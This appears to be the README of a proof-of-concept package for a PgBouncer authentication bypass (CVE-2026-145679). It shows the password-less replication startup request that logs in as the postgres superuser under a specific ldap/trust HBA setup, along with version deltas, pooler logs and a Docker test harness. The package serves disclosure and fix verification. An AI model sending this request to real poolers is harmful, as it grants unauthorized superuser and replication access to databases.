# CVE-2026-145679 — PgBouncer LDAP HBA authentication bypass for replication connections

Unauthenticated remote login as *any* user that has no `auth_file` entry
(including a backend superuser) when PgBouncer runs with `auth_type = hba`,
an `ldap` rule that covers non-replication connections, and a `replication`
rule that does not ask for a password.

| | |
|---|---|
| Product | PgBouncer (PostgreSQL connection pooler) |
| Bug class | authentication bypass / CWE-288 |
| Vulnerable | 1.25.0 – 1.26.1 (tested: 1.26.1, commit `f03e9bf`) |
| Fixed | 1.26.2 (tested: `b346c7d`, fix `adefecd` / master `1916fd9`) |
| Auth required | none |
| Impact | log in as an arbitrary `auth_file`-less user; a physical replication login yields a walsender session as that user |
| PoC type | Docker Compose: OpenLDAP + PostgreSQL backend + PgBouncer 1.26.1 / 1.26.1+fix / 1.26.2 + raw wire-protocol probe |

## Quick start

```sh
./verify.sh              # build, run the matrix, emit result.json, exit 0 on PASS
cat result.json          # structured observations + evidence_digest + checks
```

`verify.sh` builds three PgBouncer images from the pinned upstream tags,
starts them behind one HBA file, waits for readiness, and runs the same twelve
requests against all three. It needs Docker (with compose) and network access
at *build* time to fetch the PgBouncer sources; the runtime network is an
internal, target-only compose network.

Manual run:

```sh
docker compose build
docker compose up -d pg ldap pgb-vuln pgb-patched pgb-fixed
docker compose run --rm --no-deps -T client
docker compose down -v
```

## The request that should not work

```text
StartupMessage: user=postgres database=postgres replication=yes
PasswordMessage: (none)
Query: IDENTIFY_SYSTEM
```

HBA file used by all three builds (`pg_hba.conf`):

```text
# TYPE  DATABASE      USER  ADDRESS      METHOD
host    all           all   0.0.0.0/0    ldap ldapserver=ldap ldapport=1389 ldapprefix="uid=" ldapsuffix=",dc=example,dc=org"
host    replication   all   0.0.0.0/0    trust
```

`auth_file` is empty. `postgres` exists in the backend as a superuser with the
`REPLICATION` attribute and is *not* a pooler user; `alice` exists in OpenLDAP
(`uid=alice,dc=example,dc=org`, password `secret`).

## Observed vulnerable / fixed delta

| probe | 1.26.1 (vulnerable) | 1.26.1 + fix | 1.26.2 |
|---|---|---|---|
| `replication=yes`, user `postgres`, no password | **AuthenticationOk**, `IDENTIFY_SYSTEM` returns a system identifier | `FATAL: "trust" authentication failed` | `FATAL: "trust" authentication failed` |
| `replication=database`, user `postgres`, no password | password requested (LDAP) | password requested (LDAP) | password requested (LDAP) |
| normal login, `alice`/`secret` | authenticated (LDAP) | authenticated (LDAP) | authenticated (LDAP) |
| normal login, `alice`/`wrong` | `LDAP authentication failed` | — | `LDAP authentication failed` |
| normal login, `postgres`/any | `LDAP authentication failed` | — | `LDAP authentication failed` |

Vulnerable pooler log (see `expected/vulnerable.log`):

```text
LOG C-0x...: postgres/postgres@172.20.0.6:39912 login attempt: db=postgres user=postgres tls=no replication=yes
LOG S-0x...: postgres/postgres@172.20.0.3:5432 new connection to server (from 172.20.0.4:56690)
```

Fixed pooler log (see `expected/fixed.log`):

```text
LOG C-0x...: (nodb)/(nouser)@172.20.0.6:49848 no such user: postgres
LOG C-0x...: (nodb)/postgres@172.20.0.6:49848 login attempt: db=postgres user=postgres tls=no replication=yes
WARNING C-0x...: (nodb)/postgres@172.20.0.6:49848 pooler error: "trust" authentication failed
```

The `1.26.1 + fix` build exists to attribute the delta: it is the vulnerable
tag with only `fix-client-replication-hba.patch` (the upstream one-line fix)
applied. It behaves like 1.26.2 for this request.

## Files

```text
Dockerfile                     pgbouncer build (ARG tag/commit/patch) + runtime
docker-compose.yml             pg, ldap, pgb-vuln, pgb-patched, pgb-fixed, client
pg/                            PostgreSQL 16.4 backend (trust, replication enabled)
ldap/                          OpenLDAP with uid=alice,dc=example,dc=org
client/probe.py                minimal PostgreSQL wire-protocol probe
client/drive.py                readiness wait + request matrix
pgbouncer.ini, pg_hba.conf     shared pooler configuration / HBA file
userlist.txt                   empty auth_file
fix-client-replication-hba.patch  upstream fix for src/client.c
verify.sh                      deterministic harness; writes result.json
expected/                      captured matrix + pooler logs
```

## Scope and caveats

* The bypass needs the effective `replication` HBA rule to be a method that
  does not verify a password (`trust` here; `cert`/`peer` behave the same way
  for a matching identity). Password-checking methods (`md5`,
  `scram-sha-256`, `password`, `ldap`) reject the empty credential that the
  LDAP code path installs, so they do not show the bypass.
* The `replication` rule still has to match the attacker's source address, so
  in a real deployment the attacker needs to sit in the network range that the
  replication rule covers (that is what makes the rule password-less).
* Physical replication only. Logical replication (`replication=database`) uses
  the literal database name for HBA matching in both the vulnerable and the
  fixed code, so it keeps asking for the LDAP password.
* No sanitizer signature: this is a logic bug. The machine-checkable
  observation is the authentication result and the `IDENTIFY_SYSTEM` row.

## Safety

Internal compose network only (no egress), no host ports, no host mounts, no
privileged containers, no secrets in the images, all containers run as
non-root with `cap_drop: ALL` and `no-new-privileges`.
